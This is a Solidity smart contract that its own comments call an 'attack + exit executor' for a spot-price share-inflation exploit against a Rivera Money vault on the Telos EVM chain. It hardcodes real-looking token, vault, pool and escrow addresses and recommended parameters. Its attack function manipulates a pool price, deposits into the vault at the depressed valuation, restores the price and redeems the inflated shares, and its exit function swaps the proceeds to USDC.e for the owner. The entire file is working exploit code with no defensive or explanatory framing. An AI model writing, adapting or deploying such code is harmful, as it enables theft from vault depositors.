// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20E {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETHXE { function deposit() external payable; function withdraw(uint256) external; }
interface IERC4626E { function deposit(uint256, address) external returns (uint256); function redeem(uint256, address, address) external returns (uint256); }
interface IVaultE {
    function asset() external view returns (address);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function deposit(uint256, address) external returns (uint256);
    function redeem(uint256, address, address) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
}
interface IAlgebraPoolE { function swap(address, bool, int256, uint160, bytes calldata) external returns (int256, int256); }
interface IOkuPoolE { function swap(address, bool, int256, uint160, bytes calldata) external returns (int256, int256); }
interface ITelosEscrowE { function lockDuration() external view returns (uint256); function balanceOf(address) external view returns (uint256); function withdraw() external; }

/// @title EX-120 Rivera Money spot-price share-inflation executor (Telos EVM chain id 40)
/// @notice Owner-controlled attack + exit executor. No keys or secrets are stored in this contract.
/// Stages: buyWTLOS (optional for USDC.e funding) -> attack (same tx) -> wait lockDuration -> exit.
contract RiveraExecutor {
    IERC20E internal constant WTLOS = IERC20E(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IERC20E internal constant STLOS = IERC20E(0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905);
    IERC20E internal constant USDCe = IERC20E(0xF1815bd50389c46847f0Bda824eC8da914045D14);
    IVaultE internal constant VAULT = IVaultE(0x67e07BFfce318ADbA7b08618CBf4B8E271499197);
    IAlgebraPoolE internal constant ALGEBRA = IAlgebraPoolE(0xF9a8400FA03316aF5f49654D43676f8A29B164DC);
    IOkuPoolE internal constant OKU = IOkuPoolE(0xA89C1C7d0975f1A98442E96e18a292982B12b3CD);
    ITelosEscrowE internal constant ESCROW = ITelosEscrowE(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    uint160 internal constant MAX_SQRT = 1461446703485210103287273052203988822378723970341;
    uint160 internal constant MIN_SQRT = 4295128740;

    address public owner;
    event Bought(uint256 usdcIn, uint256 wtlosOut);
    event Attacked(uint256 taDepressed, uint256 sharesMinted, uint256 stlosEscrowed);
    event Exited(uint256 usdcOut);
    event Swept(address indexed token, address indexed to, uint256 amount);

    modifier onlyOwner() { require(msg.sender == owner, "not owner"); _; }

    constructor() { owner = msg.sender; }

    receive() external payable {}

    function wrapNative() external payable {
        IWETHXE(address(WTLOS)).deposit{value: msg.value}();
    }

    /// @notice Buy WTLOS with USDC.e via the live Oku WTLOS/USDC.e UniV3 pool (0.3% fee).
    function buyWTLOS(uint256 usdcIn, uint256 minWtlOut) external onlyOwner returns (uint256 out) {
        require(usdcIn > 0, "zero usdc");
        require(USDCe.transferFrom(msg.sender, address(this), usdcIn), "transferFrom");
        uint256 before = WTLOS.balanceOf(address(this));
        OKU.swap(address(this), false, int256(usdcIn), MAX_SQRT, "");
        out = WTLOS.balanceOf(address(this)) - before;
        require(out >= minWtlOut, "min WTLOS");
        emit Bought(usdcIn, out);
    }

    /// @notice Execute the spot-price share-inflation attack. Requires >= 60,000 WTLOS in this contract.
    /// @param xToStlos WTLOS minted to STLOS to push the STLOS/WTLOS pool down (45,000e18 recommended).
    /// @param depositWtlos WTLOS deposited into the vault at depressed totalAssets (10,000e18 recommended).
    /// @param pushLimit Algebra sqrtPriceX96 limit for tick -60000 (3945129629379410362911094631).
    /// @param restoreLimit Algebra sqrtPriceX96 limit above upper tick 2220 (88550787793668023840983285416).
    function attack(uint256 xToStlos, uint256 depositWtlos, uint160 pushLimit, uint160 restoreLimit) external onlyOwner {
        require(WTLOS.balanceOf(address(this)) >= 60_000e18, "need >=60k WTLOS");
        require(xToStlos > 0 && depositWtlos > 0, "zero params");
        require(pushLimit < restoreLimit, "limits");
        WTLOS.approve(address(STLOS), xToStlos);
        IERC4626E(address(STLOS)).deposit(xToStlos, address(this));

        ALGEBRA.swap(address(this), true, int256(uint256(type(uint128).max)), pushLimit, hex"01");
        uint256 taDepressed = VAULT.totalAssets();

        WTLOS.approve(address(VAULT), depositWtlos);
        uint256 shares = VAULT.deposit(depositWtlos, address(this));

        ALGEBRA.swap(address(this), false, int256(uint256(type(uint128).max)), restoreLimit, hex"01");

        uint256 sh = VAULT.balanceOf(address(this));
        require(sh > 0, "no shares");
        VAULT.redeem(sh, address(this), address(this));

        uint256 st = STLOS.balanceOf(address(this));
        if (st > 0) IERC4626E(address(STLOS)).redeem(st, address(this), address(this));
        uint256 escrowed = ESCROW.balanceOf(address(this));
        require(escrowed > 0, "no escrow");
        emit Attacked(taDepressed, shares, escrowed);
    }

    /// @notice After lockDuration (864,000 s = 10 days), withdraw escrow, wrap TLOS, sell all WTLOS -> USDC.e to owner.
    function exit(uint256 minUsdcOut) external onlyOwner returns (uint256 out) {
        ESCROW.withdraw();
        IWETHXE(address(WTLOS)).deposit{value: address(this).balance}();
        uint256 wt = WTLOS.balanceOf(address(this));
        require(wt > 0, "no WTLOS");
        uint256 before = USDCe.balanceOf(owner);
        OKU.swap(owner, true, int256(wt), MIN_SQRT, "");
        out = USDCe.balanceOf(owner) - before;
        require(out >= minUsdcOut, "min USDC");
        emit Exited(out);
    }

    function sweepToken(address token, address to) external onlyOwner {
        uint256 b = IERC20E(token).balanceOf(address(this));
        if (b > 0) require(IERC20E(token).transfer(to, b), "sweep");
        emit Swept(token, to, b);
    }

    function algebraSwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == address(ALGEBRA), "not algebra");
        if (amount0Delta > 0) require(STLOS.transfer(msg.sender, uint256(amount0Delta)), "stlos pay");
        if (amount1Delta > 0) require(WTLOS.transfer(msg.sender, uint256(amount1Delta)), "wtlos pay");
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == address(OKU), "not oku");
        if (amount0Delta > 0) require(WTLOS.transfer(msg.sender, uint256(amount0Delta)), "wtlos pay2");
        if (amount1Delta > 0) require(USDCe.transfer(msg.sender, uint256(amount1Delta)), "usdc pay");
    }
}
